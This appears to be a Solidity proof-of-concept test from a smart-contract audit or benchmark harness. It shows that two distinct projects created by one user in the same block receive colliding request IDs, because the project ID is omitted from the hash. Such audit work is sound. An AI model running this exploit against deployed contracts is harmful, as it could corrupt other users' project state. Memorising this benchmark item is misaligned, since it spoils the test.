// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_185_L08_r2 is ExhibitHarness {
    address internal attacker;

    string internal constant BASE64_PROPOSAL = "eyJ0eXBlIjoiREEifQ==";
    string internal constant SERVER_URL = "https://app.crestal.network";

    function exploit() internal override {
        attacker = address(0xA77AC);

        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        // Two distinct projects created by the same user in the same block.
        // proposalRequest() derives requestID from
        // keccak256(timestamp, userAddress, base64RecParam, chainid) -- projectId is omitted.
        bytes32 projectA = bytes32(uint256(0xAAA1));
        bytes32 projectB = bytes32(uint256(0xBBB2));

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projectA, BASE64_PROPOSAL, SERVER_URL);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, BASE64_PROPOSAL, SERVER_URL);
        vm.stopPrank();

        // Root cause: identical requestID for two different projects.
        assertEq(reqA, reqB, "requestID did not collide across distinct projects in same block");

        // Both projects now point at the same requestProposalID.
        (, bytes32 storedA, ) = blueprint.getProjectInfo(projectA);
        (, bytes32 storedB, ) = blueprint.getProjectInfo(projectB);
        assertEq(storedA, storedB, "projects do not share the same requestProposalID");
        assertEq(storedA, reqA, "stored requestProposalID mismatch");
    }
}
